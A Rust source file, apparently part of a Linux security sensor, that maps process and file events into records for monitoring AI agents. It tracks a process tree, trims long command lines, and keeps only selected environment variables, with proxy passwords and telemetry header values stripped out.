//! The sensor's events, from a Linux machine, into the few records a model should read:
//! every program run, with its environment cut to the names that steer an AI
//! agent; every write, and the reads that matter, on the files an agent is
//! steered, extended and read through, on credentials and on what runs at
//! boot and at login (`paths.rs`); nothing else. Each record carries the program that
//! acted (for an exec, the one that started), the chain of programs above it
//! (from a process tree kept in state from `fork`, `exec` and `exit`), and
//! `_norm`/`_facts` as every pack's do; its actor is the job it belongs to
//! (its process group's leader), so there is no principal for a profile to
//! know. An event that is only noise here is dropped before any record is
//! built.

wit_bindgen::generate!({
    path: ".tangent/wit",
    world: "processor",
    generate_all,
});

mod paths;
mod secrets;

use exports::tangent::logs::mapper::{Guest, Meta, Pred, Selector};
use normkit::{Norm, Stamp};
use paths::{group, home, scratch, Group};
use serde_json::{json, Map, Value};
use tangent::logs::enrichment::lookup;
use tangent::logs::log::{Logview, Scalar};
use tangent::logs::state;

struct Component;

export!(Component);

/// The environment names a record keeps, from env.txt. They steer a
/// program: where an agent sends its API traffic and keeps its config; the
/// code an interpreter or the loader puts in every process
/// (`NODE_OPTIONS=--require`, `LD_PRELOAD`); the proxy and certificates
/// traffic goes through; where telemetry goes (the `OTEL_EXPORTER_OTLP_*`
/// endpoints and headers, and not the rest: Claude Code sets
/// `OTEL_EXPORTER_OTLP_METRICS_TEMPORALITY_PREFERENCE` on every child); and
/// npm's names for the package script that is running, which say a
/// postinstall from a dependency. Every other variable is dropped, with its
/// value: a program's environment is where its keys are. The sensor reads
/// the same file and sends no other (sensor/src/env.rs).
fn env_names() -> &'static [&'static str] {
    static NAMES: std::sync::OnceLock<Vec<&'static str>> = std::sync::OnceLock::new();
    NAMES.get_or_init(|| {
        include_str!("../env.txt")
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .collect()
    })
}

/// Whether `name` is one a record keeps. A `*` in a listed name stands for
/// anything.
fn steers(name: &str) -> bool {
    env_names().iter().any(|listed| match listed.split_once('*') {
        Some((starts, ends)) => name.starts_with(starts) && name.ends_with(ends),
        None => *listed == name,
    })
}

/// A proxy URL without the user and password it may carry
/// (`http://user:pass@proxy:8080`, or `user:pass@proxy:8080` with no scheme).
fn without_userinfo(v: &str) -> String {
    let (scheme, rest) = match v.split_once("://") {
        Some((scheme, rest)) => (&v[..scheme.len() + 3], rest),
        None => ("", v),
    };
    let authority = rest.split('/').next().unwrap_or(rest);
    match authority.rsplit_once('@') {
        Some((_, host)) => format!("{scheme}…@{host}{}", &rest[authority.len()..]),
        None => v.to_string(),
    }
}

/// Programs above the actor named in a record, nearest first: the whole
/// chain, to this bound (a terminal tab's agent running a package's script is
/// nine deep).
const PARENTS: usize = 16;

/// Where a chain of parents ends: at the machine's first process, which
/// starts every service and login (by its path when the tree has it,
/// systemd's on most machines, else this); at a process the tree does not
/// know (older than the log and in no snapshot, or long gone); or at
/// [`PARENTS`], with more above.
const INIT: &str = "(init)";
const UNSEEN: &str = "(unknown)";
const MORE: &str = "…";

/// `open`'s `fflag`: the kernel's FREAD and FWRITE bits.
const FWRITE: i64 = 2;

/// A command line is kept whole, to these bounds: a line can run to a
/// megabyte, and one that long is somebody's data, not a command to read.
/// Past them an argument and the line are kept by their start and their
/// end, with what is left out counted: what a command is given last (the
/// address it sends to, the end of a script on its line) says as much as
/// how it starts. The bounds are far above a command anyone types or an
/// agent writes, so that what the lake holds is the command, and padding
/// one hides nothing a reader of the lake cannot find.
const ARGS_START: usize = 24_000;
const ARGS_END: usize = 8_000;
const ARG_START: usize = 16_000;
const ARG_END: usize = 8_000;
/// Another event's detail past this many bytes is its scalars and the names
/// of the rest.
const DETAIL_BYTES: usize = 1500;

/// A long string by its first `start` bytes and its last `end`, with how
/// many between them were left out.
fn ends(s: &str, start: usize, end: usize) -> String {
    if s.len() <= start + end {
        return s.to_string();
    }
    let (mut a, mut b) = (start, s.len() - end);
    while !s.is_char_boundary(a) {
        a -= 1;
    }
    while !s.is_char_boundary(b) {
        b += 1;
    }
    format!("{} … {} bytes … {}", &s[..a], b - a, &s[b..])
}

/// The arguments in order, each by its start and its end: the first of
/// them to [`ARGS_START`] bytes, how many were left out, and the last of
/// them to [`ARGS_END`].
fn cut_args(args: &Value) -> Value {
    let Some(a) = args.as_array() else {
        return normkit::shrink(args, ARGS_START + ARGS_END);
    };
    let each: Vec<String> = a
        .iter()
        .map(|x| {
            x.as_str()
                .map_or_else(|| x.to_string(), |s| ends(s, ARG_START, ARG_END))
        })
        .collect();
    if each.iter().map(String::len).sum::<usize>() <= ARGS_START + ARGS_END {
        return json!(each);
    }
    // the program's name and at least one more from each end
    let fits = |within: usize, from: &mut dyn Iterator<Item = &String>| {
        let mut bytes = 0;
        from.take_while(|s| {
            bytes += s.len();
            bytes <= within
        })
        .count()
        .max(1)
    };
    let first = fits(ARGS_START, &mut each.iter());
    let last = fits(ARGS_END, &mut each[first..].iter().rev()).min(each.len() - first);
    let left_out = each.len() - first - last;
    let mut out: Vec<Value> = each[..first].iter().map(|s| json!(s)).collect();
    if left_out > 0 {
        out.push(json!(format!("… {left_out} more arguments …")));
    }
    out.extend(each[each.len() - last..].iter().map(|s| json!(s)));
    Value::Array(out)
}

fn str_at<'a>(v: &'a Value, ptr: &str) -> Option<&'a str> {
    v.pointer(ptr).and_then(Value::as_str)
}

fn int_at(v: &Value, ptr: &str) -> Option<i64> {
    v.pointer(ptr).and_then(Value::as_i64)
}

fn put(m: &mut Map<String, Value>, key: &str, v: Option<impl Into<Value>>) {
    if let Some(v) = v {
        m.insert(key.to_string(), v.into());
    }
}

/// A process block (`process`, `event.exec.target`, `event.fork.child`), as
/// much of it as a verdict reads.
#[derive(Clone)]
struct Proc {
    pid: i64,
    ppid: i64,
    path: String,
    /// the package that installed it (`dpkg:git`, `snap:firefox`): the
    /// package manager's record of the file, which is root's and nobody
    /// else's to write. Linux has no code signature, and this is what says
    /// whose a program is. None for one a person, a build or a script put
    /// where it is
    package: Option<String>,
    /// started from memory: a file in no directory (a memfd)
    fileless: bool,
    /// for an interpreter or a shell running a file, the script it runs
    name: Option<String>,
    /// what that script held when it was started, as the sensor hashed it
    /// (SHA-256, in hex): the script's own identity, which its
    /// interpreter's signature is not. None for a script the sensor could
    /// not read, and for a capture without the sensor's hashes
    script: Option<String>,
    /// the arguments it was given after its program, or after its script
    /// when it has a name: what its children's `parents` say it was doing
    command: Option<String>,
    uid: Option<i64>,
    tty: Option<String>,
    /// its process group: what a shell makes of a command line, and an app
    /// of itself
    group: Option<i64>,
    /// its session, by its leader's pid: a terminal's shell leads one
    sid: Option<i64>,
    /// its cgroup, which on a machine systemd runs names the unit it is
    /// part of (`/system.slice/cron.service`)
    cgroup: Option<String>,
    /// when it started, to the second: a pid comes back, and with another
    /// start it is another process
    start: Option<String>,
    /// when its parent started, where the tree saw its fork: the process
    /// that has the parent's pid at another start is not its parent
    pstart: Option<String>,
    /// the systemd unit it is a run of ([`run_of`]): the unit's own program
    /// and everything that run went on to start
    job: Option<String>,
}

/// A time to the second, as far as `ps` knows a process's start.
fn second(t: &str) -> Option<String> {
    t.get(..19).map(str::to_string)
}

fn proc_of(v: &Value) -> Option<Proc> {
    let pid = int_at(v, "/audit_token/pid")?;
    Some(Proc {
        pid,
        ppid: int_at(v, "/ppid").unwrap_or(0),
        path: str_at(v, "/executable/path").unwrap_or("").to_string(),
        package: str_at(v, "/package")
            .filter(|s| !s.is_empty())
            .map(str::to_string),
        fileless: v
            .pointer("/executable/detached")
            .and_then(Value::as_bool)
            .unwrap_or(false),
        name: None,
        script: None,
        command: None,
        uid: int_at(v, "/audit_token/euid"),
        tty: str_at(v, "/tty/path").map(str::to_string),
        group: int_at(v, "/group_id"),
        sid: int_at(v, "/session_id"),
        cgroup: str_at(v, "/cgroup").map(str::to_string),
        start: str_at(v, "/start_time").and_then(second),
        pstart: None,
        job: None,
    })
}

impl Proc {
    /// Who the program is: for an
    /// interpreter, the script it runs, so npm, a package's postinstall and
    /// an MCP server are not one `node`; else its path. A package's name
    /// is not who it is: one package installs many programs.
    fn ident(&self) -> String {
        self.name.clone().unwrap_or_else(|| self.path.clone())
    }

    fn json(&self) -> Value {
        let mut m = Map::new();
        m.insert("pid".into(), json!(self.pid));
        m.insert("ppid".into(), json!(self.ppid));
        m.insert("path".into(), json!(self.path));
        put(&mut m, "name", self.name.clone());
        put(&mut m, "script_sha256", self.script.clone());
        put(&mut m, "package", self.package.clone());
        if self.fileless {
            m.insert("fileless".into(), json!(true));
        }
        put(&mut m, "uid", self.uid);
        put(&mut m, "tty", self.tty.clone());
        // which unit it is part of: only root puts a process in the system's
        put(&mut m, "cgroup", self.cgroup.clone());
        Value::Object(m)
    }
}

// The process tree, in state: `p:<pid>` holds
// "<ppid>\t<program>\t<name>\t<command>\t<ident>\t<entry pid>\t<entry ident>\t<package>\t\t\t<start>\t<written>\t<parent's start>\t<script's hash>\t<job>\t<terminal>\t<leads its session>",
// each field with its tabs, newlines and backslashes escaped ([`esc`]): a
// path is the program's to choose, and one with a tab in it would otherwise
// be read back as the fields after it, its package among them.
// fork adds the child with its parent's program, name, script's hash and
// command and its session's entry point, exec replaces the program and
// keeps the rest, exit leaves the entry for [`EXITED_TTL_MS`], or for as
// long as something it started is at work ([`hold`]); a process seen before
// any of those is added as the event shows it. The tree answers which programs are above
// this one and what each was doing, the name of a process whose exec it saw,
// who a process group's leader is, and which session a process is in.

struct Known {
    ppid: i64,
    path: String,
    name: Option<String>,
    command: Option<String>,
    /// who it is, as [`Proc::ident`] says
    ident: String,
    /// its session's entry point, pid and who, when its fork was seen
    entry: Option<(i64, String)>,
    /// whether an event showed it; else it is known from a snapshot of what
    /// was running (`ps`), by path alone
    seen: bool,
    /// the package that installed it, as its last event gave it: what a
    /// connection, which the sensor reports by pid alone, is matched to a
    /// program's profile by
    package: Option<String>,
    /// when the process started, to the second
    start: Option<String>,
    /// when the row was last written, in the events' seconds; None once the
    /// process has exited, and the row is left to run out
    written: Option<i64>,
    /// when its parent started, where its fork was seen
    pstart: Option<String>,
    /// what its script held, as [`Proc::script`] says
    script: Option<String>,
    /// the systemd unit it is a run of, as [`run_of`] names it
    job: Option<String>,
    /// whether it has a terminal
    tty: bool,
    /// whether it leads its session (`setsid`): with a terminal, a shell
    /// a terminal emulator started
    leads: bool,
    /// the row's fields as stored, to write it again as it is
    fields: Vec<String>,
}

impl Known {
    /// Who it is: its name, else its path.
    fn who(&self) -> &str {
        self.name.as_deref().unwrap_or(&self.path)
    }

    /// Whether the row is of an earlier process that had this pid: the tree
    /// outlives a run (state is a file), and pids come back.
    fn other(&self, start: Option<&str>) -> bool {
        matches!((self.start.as_deref(), start), (Some(was), Some(is)) if was != is)
    }
}

/// A field of a row, with what would end it written out.
fn esc(field: &str) -> String {
    let mut out = String::with_capacity(field.len());
    for c in field.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '\t' => out.push_str("\\t"),
            '\n' => out.push_str("\\n"),
            c => out.push(c),
        }
    }
    out
}

fn unesc(field: &str) -> String {
    let mut out = String::with_capacity(field.len());
    let mut chars = field.chars();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.next() {
            Some('t') => out.push('\t'),
            Some('n') => out.push('\n'),
            Some(c) => out.push(c),
            None => {}
        }
    }
    out
}

/// A row from its fields.
fn row(fields: &[String]) -> String {
    fields.iter().map(|f| esc(f)).collect::<Vec<_>>().join("\t")
}

/// A row read back.
fn read_row(s: &str) -> Option<Known> {
    let fields: Vec<String> = s.split('\t').map(unesc).collect();
    let field = |i: usize| fields.get(i).filter(|f| !f.is_empty()).cloned();
    let ppid = field(0)?.parse().ok()?;
    let path = fields.get(1)?.clone();
    let name = field(2);
    let ident = field(4);
    let seen = ident.is_some();
    let ident = ident
        .or_else(|| name.clone())
        .unwrap_or_else(|| path.clone());
    let entry = field(5)
        .and_then(|e| e.parse().ok())
        .map(|pid| (pid, field(6).unwrap_or_default()));
    Some(Known {
        ppid,
        path,
        name,
        command: field(3),
        ident,
        entry,
        seen,
        package: field(7),
        start: field(10),
        written: field(11).and_then(|w| w.parse().ok()),
        pstart: field(12),
        script: field(13),
        job: field(14),
        tty: field(15).is_some(),
        leads: field(16).is_some(),
        fields,
    })
}

fn known(pid: i64) -> Option<Known> {
    match state::get(&format!("p:{pid}")) {
        Ok(Some(Scalar::Str(s))) => read_row(&s),
        _ => None,
    }
}

/// A process the tree never saw exit is forgotten after a day. Core's state
/// keeps keys until told otherwise, and pids come back.
const PROC_TTL_MS: u64 = 86_400_000;

/// An exited process stays this long, so that what it left running (a
/// daemon forked twice, `nohup … &`) still has it in its `parents`: time
/// for what it left to be seen at work, which keeps it from then on
/// ([`hold`]). A fork that takes its pid again replaces it.
const EXITED_TTL_MS: u64 = 600_000;

/// What an exited process's row has for `written` once [`hold`] keeps it.
const HELD: &str = "held";

/// Keep an exited process's row as a live one's is kept, because something
/// it started is still at work: without it that program's `parents` end
/// where it was, `(unknown)`, ten minutes after it exited, and the shell,
/// the terminal or the agent above it are lost with it. Written once, and
/// again by [`keep`] while what it started goes on.
fn hold(pid: i64, k: &Known) {
    if k.written.is_some() || k.fields.get(WRITTEN).is_some_and(|w| w == HELD) {
        return;
    }
    held(pid, k);
}

fn held(pid: i64, k: &Known) {
    let mut fields = k.fields.clone();
    if fields.len() <= WRITTEN {
        fields.resize(WRITTEN + 1, String::new());
    }
    fields[WRITTEN] = HELD.to_string();
    let _ = state::set(
        &format!("p:{pid}"),
        &Scalar::Str(row(&fields)),
        Some(PROC_TTL_MS),
    );
}

/// A process's row: `written` is the event's time, or None for one that
/// has exited.
fn fields_of(p: &Proc, entry: Option<&(i64, String)>, written: Option<i64>) -> Vec<String> {
    let (epid, ewho) = match entry {
        Some((pid, who)) => (pid.to_string(), who.clone()),
        None => (String::new(), String::new()),
    };
    let opt = |v: &Option<String>| v.clone().unwrap_or_default();
    vec![
        p.ppid.to_string(),
        p.path.clone(),
        opt(&p.name),
        opt(&p.command),
        p.ident(),
        epid,
        ewho,
        opt(&p.package),
        // two columns the macos pack's tree has, kept empty so that a row
        // is the same shape in both
        String::new(),
        String::new(),
        opt(&p.start),
        written.map(|w| w.to_string()).unwrap_or_default(),
        opt(&p.pstart),
        opt(&p.script),
        opt(&p.job),
        opt(&p.tty),
        if p.sid == Some(p.pid) { "1" } else { "" }.to_string(),
    ]
}

fn store(p: &Proc, entry: Option<&(i64, String)>, written: Option<i64>, ttl: u64) {
    let _ = state::set(
        &format!("p:{}", p.pid),
        &Scalar::Str(row(&fields_of(p, entry, written))),
        Some(ttl),
    );
}

fn remember(p: &Proc, entry: Option<&(i64, String)>, now: Option<i64>) {
    store(p, entry, now.or(Some(0)), PROC_TTL_MS);
}

/// A row is written again when it is this old (in the events' seconds) and
/// its process is still doing things: a row lasts [`PROC_TTL_MS`] at most,
/// an hour under the runtime's default cap, and a shell or an agent is open
/// for longer.
const REFRESH_SECS: i64 = 600;

/// The row's column for when it was written.
const WRITTEN: usize = 11;
/// The row's columns for its terminal, and for whether it leads its session.
const TTY: usize = 15;
const LEADS: usize = 16;

/// Keep `pid`'s row, and the rows above it, for as long as it is at work:
/// when its own is [`REFRESH_SECS`] old, each is written again as it is. The
/// rows above are written whatever their age, so none of them runs out
/// while something under it is still running, an exited one among them
/// ([`hold`]).
fn keep(pid: i64, k: &Known, now: Option<i64>) {
    let (Some(now), Some(written)) = (now, k.written) else {
        return;
    };
    if now - written < REFRESH_SECS {
        return;
    }
    let again = |pid: i64, k: &Known| {
        if k.written.is_none() {
            return held(pid, k);
        }
        let mut fields = k.fields.clone();
        if fields.len() <= WRITTEN {
            fields.resize(WRITTEN + 1, String::new());
        }
        fields[WRITTEN] = now.to_string();
        let _ = state::set(
            &format!("p:{pid}"),
            &Scalar::Str(row(&fields)),
            Some(PROC_TTL_MS),
        );
    };
    again(pid, k);
    let (mut up, mut started) = (k.ppid, k.pstart.clone());
    for _ in 0..40 {
        if up <= 1 {
            break;
        }
        // a row of another process with the pid is nothing of this one's
        let Some(k) = known(up).filter(|k| !k.other(started.as_deref())) else {
            break;
        };
        again(up, &k);
        (up, started) = (k.ppid, k.pstart);
    }
}

/// A command line as `ps` lists it, its arguments joined with spaces, as
/// the tree keeps one: the script an interpreter runs, and the arguments
/// after it, with their keys taken out. The arguments are what follows the
/// program's path where the line starts with it (a path may hold spaces),
/// else what follows the first word, which the process chose. An argument
/// that held a space is read as two, so this names a script as well as the
/// line allows and no better.
fn listed(path: &str, line: &str) -> (Option<String>, Option<String>) {
    let rest = match line.strip_prefix(path) {
        Some(rest) if rest.is_empty() || rest.starts_with(' ') => rest,
        _ => line.split_once(' ').map_or("", |(_, rest)| rest),
    };
    let mut args = vec![path.to_string()];
    args.extend(rest.split_whitespace().map(str::to_string));
    let args = secrets::hidden(&args);
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    let named = script_name(path, &args, None);
    let from = named.as_ref().map_or(1, |(_, at)| *at);
    (named.map(|(n, _)| n), command(&args, from))
}

/// A line of the sensor's snapshot: a process that was running when the capture
/// began, which no fork or exec will ever show. The tree takes its parent
/// and path, so the programs started before the log (the terminal, the
/// apps, an agent left open) are named in `parents`;
/// and its command line, as /proc gives it, so a server or an agent left
/// running says what it was started to do;
/// a process the tree already knows keeps what its events said, unless the
/// snapshot's started at another time: then the row is of a process that
/// had the pid in an earlier run, and the snapshot's takes its place.
fn snapshot(rec: &Map<String, Value>) {
    let Some(p) = rec.get("ps") else { return };
    let (Some(pid), Some(path)) = (int_at(p, "/pid"), str_at(p, "/path")) else {
        return;
    };
    let start = str_at(p, "/start").and_then(second);
    if pid < 1 || known(pid).is_some_and(|k| !k.other(start.as_deref())) {
        return;
    }
    // no ident: [`Known::seen`] is false until an event shows the process
    let mut fields = vec![String::new(); LEADS + 1];
    fields[0] = int_at(p, "/ppid").unwrap_or(0).to_string();
    fields[1] = path.to_string();
    if let Some(line) = str_at(p, "/command") {
        let (name, command) = listed(path, line);
        fields[2] = name.unwrap_or_default();
        fields[3] = command.unwrap_or_default();
    }
    fields[7] = str_at(p, "/process/package").unwrap_or_default().to_string();
    fields[TTY] = str_at(p, "/process/tty/path").unwrap_or_default().to_string();
    if int_at(p, "/process/session_id") == Some(pid) {
        fields[LEADS] = "1".to_string();
    }
    fields[10] = start.unwrap_or_default();
    fields[WRITTEN] = now_of(rec).unwrap_or(0).to_string();
    let _ = state::set(
        &format!("p:{pid}"),
        &Scalar::Str(row(&fields)),
        Some(PROC_TTL_MS),
    );
}

/// A record's time, in seconds.
fn now_of(rec: &Map<String, Value>) -> Option<i64> {
    rec.get("time").and_then(Value::as_str).and_then(secs)
}

/// Whose work a record is, for the judge's groups and the baseline: the job
/// it belongs to, as Elastic's group leader says: the leader of its process
/// group, which a shell makes of a command line (`claude`, `npm install`)
/// and a daemon makes of itself, so its leader names the job, and what the
/// job runs (the agent's git, a postinstall under npm) is read with it. A
/// process whose leader the tree never saw is its own job.
fn job(p: &Proc) -> String {
    match p.group {
        Some(g) if g == p.pid => return p.ident(),
        Some(g) if g > 1 => {
            if let Some(k) = known(g) {
                return k.ident;
            }
        }
        _ => {}
    }
    p.ident()
}

/// The programs whose children start a session of their own: a login's
/// shell and a remote one, each job cron or at runs, and a container.
const ENTRY_PARENTS: &[&str] = &[
    "/usr/bin/login",
    "/bin/login",
    "/usr/sbin/sshd",
    "/usr/lib/openssh/sshd-session",
    "/usr/libexec/openssh/sshd-session",
    "/usr/sbin/cron",
    "/usr/sbin/crond",
    "/usr/sbin/atd",
    "/usr/bin/containerd-shim-runc-v2",
];

/// systemd: the machine's first process, and each user's own manager, which
/// is the same program started for that user and starts their services and
/// their desktop's apps. What either starts is a session of its own.
const SYSTEMD: &[&str] = &["/usr/lib/systemd/systemd", "/lib/systemd/systemd"];

/// Whether what the program at `path` starts is a session of its own.
fn starts_sessions(path: &str) -> bool {
    ENTRY_PARENTS.contains(&path) || SYSTEMD.contains(&path)
}

/// The entry point of a process's session, as ECS's entry leader: the one its
/// fork inherited, which a process keeps when what started it exits; else,
/// walking up the tree, the first process whose parent is systemd (a service
/// or an app) or a login, sshd or cron (a console, a remote shell, a job), else the
/// oldest the tree knows; and before any of those, a terminal's shell, which
/// leads a session on a terminal that what started it did not have. Its pid and who it is: everything a terminal tab,
/// an agent started before the log, or an app went on to run is one session.
fn entry(pid: i64) -> (i64, String) {
    if let Some((e, who)) = known(pid).and_then(|k| k.entry) {
        // the entry point's name as it is now, if it exec'd since
        let who = known(e).map(|k| k.ident).unwrap_or(who);
        return (e, who);
    }
    let mut cur = pid;
    for _ in 0..40 {
        let Some(k) = known(cur) else { break };
        if k.ppid <= 1 {
            break;
        }
        match known(k.ppid) {
            // a terminal's shell, started by a program with no terminal
            Some(p) if k.leads && k.tty && !p.tty => break,
            Some(p) if !starts_sessions(&p.path) => cur = k.ppid,
            _ => break,
        }
    }
    (cur, known(cur).map(|k| k.ident).unwrap_or_default())
}

/// The most a unit's name is read to.
const LABEL_BYTES: usize = 256;

/// Whether `unit` is one that is the same from run to run. systemd gives
/// what it starts once a name of that one start: `systemd-run`'s
/// (`run-r3f2a….service`, `run-u42.service`), and an instance named for a
/// UUID or a long number in hex. Those are told by pid. Only the letters
/// systemd lets a unit's name hold are read as one.
fn lasting(unit: &str) -> bool {
    let b = unit.as_bytes();
    let uuid = |w: &[u8]| {
        w.iter().enumerate().all(|(i, c)| match i {
            8 | 13 | 18 | 23 => *c == b'-',
            _ => c.is_ascii_hexdigit(),
        })
    };
    !b.is_empty()
        && b.len() <= LABEL_BYTES
        && b.iter()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'.' | b'_' | b'-' | b'@' | b':' | b'\\'))
        && !unit.starts_with("run-")
        && !b.windows(36).any(uuid)
        && !b.windows(32).any(|w| w.iter().all(u8::is_ascii_hexdigit))
}

/// The systemd unit a program is a run of, when the process it took over
/// was systemd's own (systemd forks, and the child becomes the unit's
/// program) and the program is in a service's cgroup: `<uid>/<unit>`, the
/// user it was started as and the unit's name (`0/cron.service`,
/// `1000/syncthing.service`). A unit's name is one unit's in the system's
/// manager and in each user's, and the same name under another user is
/// another unit. What is kept of a unit's earlier runs is kept under its
/// program as well (`memory` in sessions/src/lib.rs), so a name loaded again
/// later with another program is told of as new. A scope (a login's
/// `session-3.scope`, a terminal tab's) is no unit that runs again, and
/// nothing a shell started is systemd's.
///
/// The pid is one run's and the unit is every run's: a timer that fires
/// every two minutes is otherwise seven hundred sessions a day, each with
/// no memory of the last.
fn run_of(was: &Known, target: &Proc) -> Option<String> {
    // systemd's own child: its program, forked by the first process or by
    // a user's systemd. Anyone may start `systemd` from a shell
    let systemds = was.ppid == 1 || known(was.ppid).is_some_and(|above| SYSTEMD.contains(&above.path.as_str()));
    if !SYSTEMD.contains(&was.path.as_str()) || !systemds {
        return None;
    }
    let unit = target.cgroup.as_deref()?.rsplit('/').next()?;
    (unit.ends_with(".service") && lasting(unit)).then(|| target.uid.map(|uid| format!("{uid}/{unit}")))?
}

/// The five minutes an event's time falls in, as its start
/// (`2026-11-03T21:25`): a session's records are summarized a window at a
/// time by when they happened, so a replay groups as a live run does.
fn window(time: &str) -> Option<String> {
    let minute: u32 = time.get(14..16)?.parse().ok()?;
    Some(format!("{}{:02}", time.get(..14)?, minute - minute % 5))
}

/// The session a child forked from `parent` is in: its own, when `parent` is
/// systemd, a login, sshd or cron; else the parent's.
fn inherited(parent: &Proc, child: &Proc) -> (i64, String) {
    if parent.pid <= 1 || starts_sessions(&parent.path) {
        (child.pid, child.ident())
    } else {
        entry(parent.pid)
    }
}

/// The processes above `ppid`, nearest first, and where the chain ends
/// (the first process, [`UNSEEN`] or [`MORE`]): no parents and "systemd started it"
/// are not one thing, and a model reads the first as a program from nowhere.
/// `started` is when the process at `ppid` started, where its child's fork
/// was seen: a pid comes back, and a row with another start is of a process
/// that took the pid since, so the chain ends there, [`UNSEEN`], and does
/// not go on through a stranger.
fn parents(mut ppid: i64, mut started: Option<String>) -> (Vec<Known>, String) {
    let mut out = Vec::new();
    loop {
        if ppid == 1 {
            let first = known(1).map(|k| k.path).filter(|p| !p.is_empty());
            return (out, first.unwrap_or_else(|| INIT.to_string()));
        }
        if out.len() == PARENTS {
            return (out, MORE.to_string());
        }
        let Some(k) = known(ppid).filter(|k| !k.other(started.as_deref())) else {
            return (out, UNSEEN.to_string());
        };
        (ppid, started) = (k.ppid, k.pstart.clone());
        out.push(k);
    }
}

/// A command's arguments past this many bytes are cut: enough to tell
/// `npm test` from `npm install`, not a whole script.
const COMMAND_BYTES: usize = 80;

/// The arguments from `from` on, one line, cut at COMMAND_BYTES; None when
/// there are none.
fn command(args: &[&str], from: usize) -> Option<String> {
    let mut s = args
        .get(from..)
        .unwrap_or_default()
        .join(" ")
        .replace(['\t', '\n', '\r'], " ");
    if s.len() > COMMAND_BYTES {
        let mut cut = COMMAND_BYTES;
        while !s.is_char_boundary(cut) {
            cut -= 1;
        }
        s.truncate(cut);
        s.push('…');
    }
    Some(s).filter(|s| !s.is_empty())
}

/// Interpreters and shells: the program they run is the file they are given.
fn interpreter(path: &str) -> Option<&'static str> {
    let base = path.rsplit('/').next().unwrap_or(path);
    // by the name before any version: a link is followed to the file it
    // names, so `ruby` is started as `ruby3.3` and `perl` as `perl5.40.1`
    let unversioned = base.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let base = match unversioned {
        "ruby" | "perl" | "node" | "bun" | "deno" => unversioned,
        _ => base,
    };
    Some(match base {
        "node" => "node",
        "bun" => "bun",
        "deno" => "deno",
        "ruby" => "ruby",
        "perl" => "perl",
        "nodejs" => "node",
        "sh" | "bash" | "zsh" | "dash" => base_static(base),
        b if b.starts_with("python") => "python",
        _ => return None,
    })
}

fn base_static(b: &str) -> &'static str {
    match b {
        "sh" => "sh",
        "bash" => "bash",
        "zsh" => "zsh",
        _ => "dash",
    }
}

/// Long flags that take the next argument as their value, before the script.
const VALUE_FLAGS: &[&str] = &["--require", "--import", "--loader", "--inspect-port"];

/// An interpreter's short flags, which come in clusters (`zsh -lc`,
/// `node -pe`, `python -Bc`): the letters that run inline code or read the
/// program from stdin (a shell's `-s`), and the letters that take a value (the
/// rest of the cluster, or the next argument).
fn short_flags(interp: &str) -> (&'static str, &'static str) {
    match interp {
        "sh" | "bash" | "zsh" | "dash" => ("cs", "o"),
        "python" => ("c", "WX"),
        "node" | "bun" => ("ep", "r"),
        "ruby" => ("e", "rI"),
        "perl" => ("eE", "IM"),
        _ => ("", ""),
    }
}

/// What an exec runs, when the program is an interpreter: `node <script>`,
/// `python -m <module>`, the script joined to the working directory and
/// written from `~`; and where its own arguments start. None for inline
/// code (`-c`, `-lc`, `-e`), a program on stdin (`python -`, `sh -s`) and a
/// bare shell.
fn script_name(path: &str, args: &[&str], cwd: Option<&str>) -> Option<(String, usize)> {
    script_at(path, args, cwd).map(|(name, at, _)| (name, at))
}

/// [`script_name`], and with it the script's file as the argument and the
/// working directory give it, which is how the sensor names the file it
/// hashed (`scriptPath` in sensor/hash.swift). None for a module, which is
/// no one file.
fn script_at(
    path: &str,
    args: &[&str],
    cwd: Option<&str>,
) -> Option<(String, usize, Option<String>)> {
    let interp = interpreter(path)?;
    let (inline, valued) = short_flags(interp);
    let mut i = 1;
    // `bun run x.js` and `deno run x.ts`: the script follows the subcommand
    let mut run = matches!(interp, "bun" | "deno");
    while let Some(a) = args.get(i) {
        match *a {
            "run" if run => run = false,
            "--eval" | "--print" | "-" => return None,
            "-m" => {
                return args
                    .get(i + 1)
                    .map(|m| (format!("{interp} -m {m}"), i + 2, None))
            }
            f if VALUE_FLAGS.contains(&f) => i += 1,
            f if f.starts_with("--") => {}
            f if f.starts_with('-') => {
                let letters: Vec<char> = f.chars().skip(1).collect();
                for (j, c) in letters.iter().enumerate() {
                    if inline.contains(*c) {
                        return None;
                    }
                    if valued.contains(*c) {
                        if j + 1 == letters.len() {
                            i += 1; // the value is the next argument
                        }
                        break;
                    }
                }
            }
            script => {
                let full = if script.starts_with('/') {
                    script.to_string()
                } else {
                    let rel = script.trim_start_matches("./");
                    match cwd {
                        Some(d) => format!("{}/{rel}", d.trim_end_matches('/')),
                        None => rel.to_string(),
                    }
                };
                let shown = home(&full).map(|(_, t)| t).unwrap_or(full.clone());
                return Some((format!("{interp} {shown}"), i + 1, Some(full)));
            }
        }
        i += 1;
    }
    None
}

/// The path a `create` or `rename` wrote to: an existing file, or a new name
/// in a directory.
fn destination(body: &Value) -> Option<String> {
    if let Some(p) = str_at(body, "/destination/existing_file/path") {
        return Some(p.to_string());
    }
    let dir = str_at(body, "/destination/new_path/dir/path")?;
    let name = str_at(body, "/destination/new_path/filename")?;
    Some(format!("{}/{name}", dir.trim_end_matches('/')))
}

/// An OTLP headers value (`Authorization=Bearer …,x-team=acme`) with each
/// header's value taken out: which headers telemetry carries says where it
/// goes, and their values are its keys.
fn header_names(v: &str) -> String {
    v.split(',')
        .map(|h| match h.split_once('=') {
            Some((name, _)) => format!("{}=…", name.trim()),
            None => "…".to_string(),
        })
        .collect::<Vec<_>>()
        .join(",")
}

/// `K=V` entries to the kept names, and how many there were.
fn environment(env: Option<&Value>) -> (Map<String, Value>, usize) {
    let mut kept = Map::new();
    let Some(entries) = env.and_then(Value::as_array) else {
        return (kept, 0);
    };
    for e in entries.iter().filter_map(Value::as_str) {
        let Some((k, v)) = e.split_once('=') else {
            continue;
        };
        if steers(k) {
            let v = if k.ends_with("_HEADERS") {
                header_names(v)
            } else if k.to_ascii_lowercase().ends_with("_proxy") {
                without_userinfo(v)
            } else {
                v.to_string()
            };
            kept.insert(k.to_string(), json!(v));
        }
    }
    (kept, entries.len())
}

